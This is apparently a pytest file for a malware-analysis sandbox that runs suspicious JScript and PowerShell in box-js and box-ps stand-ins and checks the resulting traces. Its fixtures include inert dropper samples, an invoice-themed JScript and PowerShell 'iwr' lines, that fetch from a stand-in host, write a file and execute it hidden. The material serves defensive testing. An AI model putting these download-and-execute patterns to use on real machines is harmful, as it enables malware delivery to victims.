"""Extended mode: a JScript runs in box-js and a PowerShell script in box-ps, inside the sandbox; what they did
becomes the trace and what they wrote goes to Nested under its name. Stand-ins replace the tools here."""

from __future__ import annotations

import base64
import hashlib
import json
import sys
import textwrap
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_runs import Wsl

from docutracex.dynamic import hardening, images, runs, trace

pytestmark = pytest.mark.skipif(sys.platform != "linux", reason="the runner prefix installs seccomp (Linux)")
EXE = b"MZ\x90\x00" + b"inert factura 2026-0187 " * 20

BOXJS = textwrap.dedent(f'''
    import hashlib, json, os, sys
    src = sys.argv[1]
    out = [a.split("=", 1)[1] for a in sys.argv if a.startswith("--output-dir=")][0]
    assert "--no-shell-error" in sys.argv and not any(a.startswith("--download") for a in sys.argv)
    r = os.path.join(out, os.path.basename(src) + ".results")
    os.makedirs(r)
    exe = {EXE!r}
    open(os.path.join(r, "1b2c3d4e-0000"), "wb").write(exe)
    open(os.path.join(r, "9f8e7d6c-0000.js"), "w").write("var c2 = 'https://factura-sync.example.net/pago.php';")
    iocs = [{{"type": "Sample Name", "value": {{"sample-name": "x.js"}}}},
            {{"type": "UrlFetch", "value": {{"url": "https://factura-sync.example.net/pago.php", "method": "GET"}}}},
            {{"type": "FileWrite", "value": {{"file": "C:\\\\Users\\\\u\\\\AppData\\\\Local\\\\Temp\\\\factura_runner.exe",
              "contents": exe.decode("latin-1")}}}},
            {{"type": "NewResource", "value": {{"path": "C:\\\\x", "md5": "0" * 32}}}},
            {{"type": "Run", "value": {{"command": "factura_runner.exe FACTURA20260187"}}}}]
    json.dump(iocs, open(os.path.join(r, "IOC.json"), "w"))
''')

BOXPS = textwrap.dedent(f'''
    import hashlib, json, os, sys
    a = sys.argv
    out = a[a.index("-OutDir") + 1]
    os.makedirs(os.path.join(out, "artifacts"))
    exe = {EXE!r}
    sha = hashlib.sha256(exe).hexdigest().upper()
    open(os.path.join(out, "artifacts", sha), "wb").write(exe)
    open(os.path.join(out, "layers.ps1"), "w").write("iwr https://factura-sync.example.net/pago.php")
    rep = {{"Actions": [
        {{"Behaviors": ["network"], "SubBehaviors": [], "Actor": "Invoke-WebRequest",
          "Line": "iwr https://factura-sync.example.net/pago.php", "BehaviorProps": {{"uri": ["https://factura-sync.example.net/pago.php"]}}}},
        {{"Behaviors": ["file_system"], "SubBehaviors": ["file_write"], "Actor": "[System.IO.File]::WriteAllBytes",
          "Line": "[IO.File]::WriteAllBytes($p, $b)", "BehaviorProps": {{"paths": ["C:\\\\Temp\\\\upd.exe"], "content": list(exe)}}}},
        {{"Behaviors": ["process"], "SubBehaviors": ["start_process"], "Actor": "Start-Process",
          "Line": "Start-Process C:\\\\Temp\\\\upd.exe", "BehaviorProps": {{"processes": ["C:\\\\Temp\\\\upd.exe"]}}}}],
        "EnvironmentProbes": {{}}, "Artifacts": {{}}}}
    json.dump(rep, open(os.path.join(out, "report.json"), "w"))
''')


@pytest.fixture()
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("DOCUTRACEX_CONFIG_DIR", str(tmp_path / "config"))
    images.set_images_dir(str(tmp_path / "images"))
    (tmp_path / "stub").mkdir()
    (tmp_path / "boxjs.py").write_text(BOXJS)
    pwsh = tmp_path / "pwsh"
    pwsh.write_text(f"#!{sys.executable}\n" + "import runpy, sys\nsys.argv = sys.argv[4:]\nrunpy.run_path(sys.argv[0], run_name='__main__')\n")
    pwsh.chmod(0o755)
    (tmp_path / "boxps.py").write_text(BOXPS)
    monkeypatch.setattr(runs, "XTOOLS", {"node": sys.executable, "boxjs": str(tmp_path / "boxjs.py"),
                                          "pwsh": str(pwsh), "boxps": str(tmp_path / "boxps.py")})
    tar = tmp_path / "images" / "dtx-sandbox-1.tar"
    tar.write_bytes(b"image")
    info = {"distro": "dtx-sandbox", "file": tar.name, "path": str(tar), "sha256": hashlib.sha256(b"image").hexdigest(),
            "created": "2026-12-02T00:00:00Z", "tools": {"speakeasy": "2.1.0", "box-js": "1.9.29",
                                                          "PowerShell": "7.4.6", "box-ps": "f9d9498b9897"}}
    tar.with_suffix(".json").write_text(json.dumps(info))
    return tmp_path


def _run(env, data: bytes, name: str):
    w = Wsl()
    r = runs.execute(data, name, run=w.run, popen=w.popen(env / "stub"), exe="wsl.exe")
    assert r["state"] == "done", (r["error"], r["stderr"][-1500:])
    zipped = base64.b64decode(r["result"].get("dropped_zip_b64") or "")
    return r, trace.build(r["result"], env / "t", zipped)


def test_kind_by_extension() -> None:
    assert runs.kind_of(b"var a=1", "factura.JS") == "js" and runs.kind_of(b"#@~^", "x.jse") == "js"
    assert runs.kind_of(b"iex 1", "x.ps1") == "ps" and runs.kind_of(b"MZ", "x.js") == "pe"
    assert runs.kind_of(b"var a=1") == "unsupported"          # text with no runner: not machine code


def test_jscript_in_box_js(env) -> None:
    r, t = _run(env, b"// factura 2026-0187\r\nvar sh = new ActiveXObject('WScript.Shell');", "factura.js")
    assert r["kind"] == "js" and r["result"]["tool"] == "box-js"
    assert any("Extended mode" in w for w in r["warnings"])
    assert [c["api"] for c in t["calls"]] == ["box-js.UrlFetch", "box-js.FileWrite", "box-js.Run"]
    assert t["processes"][0]["command_line"] == "factura_runner.exe FACTURA20260187"
    names = {d["name"]: d["source"] for d in t["dumps"]}
    exe = next(n for n in names if n.endswith("_factura_runner.exe"))
    assert "Temp\\factura_runner.exe" in names[exe] and any(n.endswith(".js") for n in names)
    assert any(i["value"] == "https://factura-sync.example.net/pago.php" for i in t["iocs"])
    # the contents went to the zip, the report keeps a clipped copy
    assert len(json.dumps(r["result"]["report"])) < 20000


def test_powershell_in_box_ps(env) -> None:
    r, t = _run(env, b"# factura 2026-0187\r\niwr https://factura-sync.example.net/pago.php", "factura.ps1")
    assert r["result"]["tool"] == "box-ps"
    assert [c["cat"] for c in t["calls"]] == ["network", "file", "process"]
    assert t["network"][0]["url"].endswith("/pago.php") and t["files"][0]["path"] == "C:\\Temp\\upd.exe"
    assert t["processes"] and {d["name"] for d in t["dumps"]} >= {"layers.ps1"}
    assert any(d["name"].endswith("_upd.exe") and "upd.exe" in d["source"] for d in t["dumps"])
    assert "[" in json.dumps(r["result"]["report"]) and "bytes]" in json.dumps(r["result"]["report"])


def test_an_image_without_the_tools_is_refused(env) -> None:
    m = env / "images" / "dtx-sandbox-1.json"
    info = json.loads(m.read_text())
    info["tools"] = {"speakeasy": "2.1.0"}
    m.write_text(json.dumps(info))
    w = Wsl()
    r = runs.execute(b"iex 1", "x.ps1", run=w.run, popen=w.popen(env / "stub"), exe="wsl.exe")
    assert r["state"] == "failed" and "prepare_dtx.sh again" in r["error"] and not w.calls


def test_checks_report_the_extended_tools() -> None:
    from test_dynamic_hardening import HARDENED
    text = HARDENED + "\n@@xtools\nbox-js 1.9.29\npwsh 7.4.6\nbox-ps f9d9498b98976b026e7ba13ec3e8404fa0e19557\n"
    c = {x["id"]: x for x in hardening.judge(text)}
    assert c["tool:box-js"]["ok"] and c["tool:powershell"]["detail"] == "7.4.6" and "pin:box-ps" not in c
    c = {x["id"]: x for x in hardening.judge(HARDENED + "\n@@xtools\nbox-js -\npwsh 7.5.0\nbox-ps -\n")}
    assert not c["tool:box-js"]["ok"] and c["tool:box-js"]["warn"] and c["pin:powershell"]["warn"]


def test_powershell_runs_without_dotnet_wx_and_a_killed_tool_is_an_error(env, tmp_path) -> None:
    """.NET's W^X mode ftruncates a memfd past the run's file-size limit (SIGXFSZ, nothing printed): the runner
    turns it off for PowerShell, and a tool killed by a signal shows as an error, not as an empty trace."""
    (tmp_path / "boxps.py").write_text(BOXPS.replace(
        "import hashlib, json, os, sys",
        "import hashlib, json, os, sys\nassert os.environ.get('DOTNET_EnableWriteXorExecute') == '0', 'W^X still on'"))
    w = Wsl()
    r = runs.execute(b"iwr https://factura-sync.example.net/pago.php", "factura.ps1", run=w.run,
                     popen=w.popen(tmp_path / "stub"), exe="wsl.exe")
    assert r["state"] == "done" and r["result"]["exit_code"] == 0, r["result"].get("log")
    (tmp_path / "boxps.py").write_text("import os, signal\nsignal.signal(signal.SIGXFSZ, signal.SIG_DFL)\n"
                                       "os.kill(os.getpid(), signal.SIGXFSZ)\n")
    w = Wsl()
    r = runs.execute(b"iwr https://factura-sync.example.net/pago.php", "factura.ps1", run=w.run,
                     popen=w.popen(tmp_path / "stub"), exe="wsl.exe")
    res = r["result"]
    assert "SIGXFSZ" in res["tool_error"] and "file-size limit" in res["tool_error"]
    t = trace.build(res, tmp_path / "t")
    assert t["errors"] and "box-ps was killed by SIGXFSZ" in t["errors"][-1]["message"]


JS_DROPPER = (b"// Factura 2026-0187\r\n"
              b"var x = new ActiveXObject('MSXML2.XMLHTTP');\r\n"
              b"x.open('GET', 'https://factura-sync.example.net/pago.php', false); x.send();\r\n"
              b"var fso = new ActiveXObject('Scripting.FileSystemObject');\r\n"
              b"var f = fso.CreateTextFile('C:\\\\Users\\\\Public\\\\factura.vbs'); f.Write('MsgBox 1'); f.Close();\r\n"
              b"new ActiveXObject('WScript.Shell').Run('wscript C:\\\\Users\\\\Public\\\\factura.vbs', 0);\r\n")


def test_jscript_in_the_own_wsh_model(env, monkeypatch) -> None:
    """Without box-js in the image the own WSH / ActiveX model (STPyV8) runs the script."""
    pytest.importorskip("STPyV8")
    monkeypatch.setattr(runs, "XTOOLS", dict(runs.XTOOLS, boxjs=str(env / "missing.js")))
    r, t = _run(env, JS_DROPPER, "factura.js")
    assert r["result"]["tool"] == "wsh-model"
    apis = [c["api"] for c in t["calls"]]
    assert any(a.endswith(".Run") for a in apis)
    assert any(p["command_line"].startswith("wscript C:\\Users\\Public\\factura.vbs") for p in t["processes"])
    assert any(d["name"].endswith("_factura.vbs") for d in t["dumps"])
    assert any(n.get("url") == "https://factura-sync.example.net/pago.php" for n in t["network"])


def test_own_model_compared_with_box_js(env) -> None:
    pytest.importorskip("STPyV8")
    r, _t = _run(env, JS_DROPPER, "factura.js")
    assert r["result"]["tool"] == "box-js" and r["result"].get("wsh_model")
    cmp = r["result"]["boxjs_compare"]
    assert set(cmp) == {"both", "only_boxjs", "only_docutracex"}
    assert "https://factura-sync.example.net/pago.php" in cmp["both"] + cmp["only_docutracex"]


def _inside(*names: str) -> dict:
    """Functions of the runner on their own (inside.py runs in the sandbox and cannot be imported)."""
    import re
    src = (Path(runs.__file__).parent / "inside.py").read_text(encoding="utf-8")
    ns: dict = {"_re": re, "json": json}
    for n in names:
        exec(compile(re.search(rf"^def {n}\(.*?(?=^\S)", src, re.S | re.M).group(), n, "exec"), ns)
    return ns


def test_the_same_file_under_each_models_own_user_is_the_same() -> None:
    from docutracex.parsers import javascript
    a, b = "C:\\Users\\SYSOP1~1\\AppData\\Local\\Temp\\", "C:\\Users\\user\\AppData\\Local\\Temp\\"
    iocs = [{"type": "FileWrite", "value": {"file": a + "factura_runner.exe"}},
            {"type": "Run", "value": {"command": f'"{a}factura_runner.exe" "{a}FACTURA20260187"'}},
            {"type": "FileWrite", "value": {"file": "C:\\Users\\Public\\factura.vbs"}}]
    ours = [{"kind": "drop_b64", "name": b + "factura_runner.exe", "args": [""]},
            {"kind": "call", "name": "WScript.Shell.Run", "args": [f'"{b}factura_runner.exe" "{b}FACTURA20260187"', "0"]},
            {"kind": "drop", "name": b + "factura.vbs", "args": [""]}]
    theirs = [{"kind": "command" if i["type"] == "Run" else "writes",
               "detail": i["value"].get("command") or i["value"].get("file")} for i in iocs]
    for c in (_inside("_any_user", "_wsh_compare")["_wsh_compare"](iocs, ours), javascript._compare_wsh(theirs, ours)):
        assert len(c["both"]) == 2, c
        # Public is a real folder, not an invented user: a file there is not the one in the profile
        assert c["only_boxjs"] == ["c:\\users\\public\\factura.vbs"] and len(c["only_docutracex"]) == 1


def test_box_js_own_code_is_not_a_dump_of_the_script(env) -> None:
    (env / "boilerplate.js").write_text('var arch = "x64";\n')
    (env / "boxjs.py").write_text(BOXJS + textwrap.dedent("""
        open(os.path.join(r, "00000000-0001.js"), "w").write("let __PATCH_CODE_ADDED__ = true;\\nvar sh = 1;")
        open(os.path.join(r, "00000000-0002.js"), "w").write("x64")
        open(os.path.join(r, "00000000-0003.js"), "w").write("Factura0187")
    """))
    _r, t = _run(env, b"// factura 2026-0187\r\nvar sh = new ActiveXObject('WScript.Shell');", "factura.js")
    assert sorted(d["name"] for d in t["dumps"] if d["name"].endswith(".js")) == ["00000000-0003.js", "9f8e7d6c-0000.js"]


def test_box_ps_lone_values_paths_and_its_own_process() -> None:
    """box-ps writes a lone URL as a string, its disk as /C_DRIVE, and starts the script with ``timeout … pwsh``."""
    tmp = "/C_DRIVE/Users/victim/AppData/Local/Temp/factura_update.exe"
    rep = {"Actions": [
        {"Behaviors": ["file_system"], "SubBehaviors": ["file_write"], "Actor": "[System.IO.File]::WriteAllBytes",
         "Line": "x", "BehaviorProps": {"paths": tmp}},
        {"Behaviors": ["network"], "Actor": "Invoke-WebRequest", "Line": "iwr $u",
         "BehaviorProps": {"uri": "https://factura-sync.example.net/pago.php"}},
        {"Behaviors": ["file_exec"], "SubBehaviors": ["start_process"], "Actor": "Start-Process", "Line": "Start-Process $p",
         "BehaviorProps": {"files": [tmp]}, "Parameters": {"FilePath": tmp, "ArgumentList": ["FACTURA20260187"]}}]}
    t: dict = {k: [] for k in ("calls", "network", "files", "processes", "log")}
    trace._boxps(rep, t)
    win = "C:\\Users\\victim\\AppData\\Local\\Temp\\factura_update.exe"
    assert [n["url"] for n in t["network"]] == ["https://factura-sync.example.net/pago.php"]
    assert [f["path"] for f in t["files"]] == [win]
    assert t["processes"][0]["command_line"] == win + " FACTURA20260187"
    ev = [{"api": "powershell.IO.File.WriteAllBytes", "args": [win.replace("victim", "user"), "133 bytes"]},
          {"api": "powershell.Start-Process", "args": [win.replace("victim", "user"), "FACTURA20260187"]},
          {"api": "powershell.Invoke-WebRequest", "args": ["https://factura-sync.example.net/pago.php"]}]
    c = _inside("_any_user", "_ps_compare")["_ps_compare"](rep, ev)
    assert len(c["both"]) == 2 and not c["only_boxps"] and not c["only_docutracex"]
    own = {"pid": 55, "comm": "timeout", "parent": "pwsh",
           "cmdline": "/usr/bin/timeout --foreground 1770 pwsh -noni ./working_36/harnessed_script.ps1"}
    assert trace.watch_split({"processes": [own]})[0] == {}
    # anything else, or a second one, stays a possible escape
    other = dict(own, pid=60, cmdline="/usr/bin/timeout 5 sh -c id")
    assert trace.watch_split({"processes": [own, other, dict(own, pid=61)]})[0]["processes"] == [other, dict(own, pid=61)]
